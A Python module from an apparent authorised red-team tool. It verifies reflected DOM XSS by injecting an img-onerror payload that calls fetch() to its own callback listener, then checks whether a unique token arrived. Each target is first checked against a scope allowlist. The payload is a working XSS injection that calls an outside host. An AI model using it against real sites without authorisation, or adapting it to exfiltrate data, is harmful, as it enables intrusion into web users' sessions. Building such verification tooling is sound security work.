import secrets

from playwright.sync_api import sync_playwright

from redteam.transport.allowlist import check_allowed
from redteam.verify.callback_listener import CallbackListener


def verify_reflected_dom_xss(target_url: str, param: str, timeout_ms: int = 5000) -> dict:
    """
    Confirms XSS only if a callback carrying a unique token actually reaches
    our listener — never on the page just "looking" exploitable.
    Returns a dict usable as a Finding's verified_poc.
    """
    check_allowed(target_url)

    token = secrets.token_hex(8)
    listener = CallbackListener()
    listener.start()

    payload = (
        f"<img src=x onerror=\"fetch('{listener.callback_url}/{token}')\">"
    )
    url = f"{target_url}?{param}={payload}"

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(
                executable_path="/usr/bin/chromium", args=["--no-sandbox"]
            )
            page = browser.new_page()
            check_allowed(url)
            page.goto(url, timeout=timeout_ms)
            page.wait_for_timeout(1000)  # give the injected script time to fire
            browser.close()
    finally:
        confirmed = listener.received(token)
        listener.stop()

    return {
        "confirmed": confirmed,
        "token": token,
        "payload": payload,
        "target_url": url,
    }
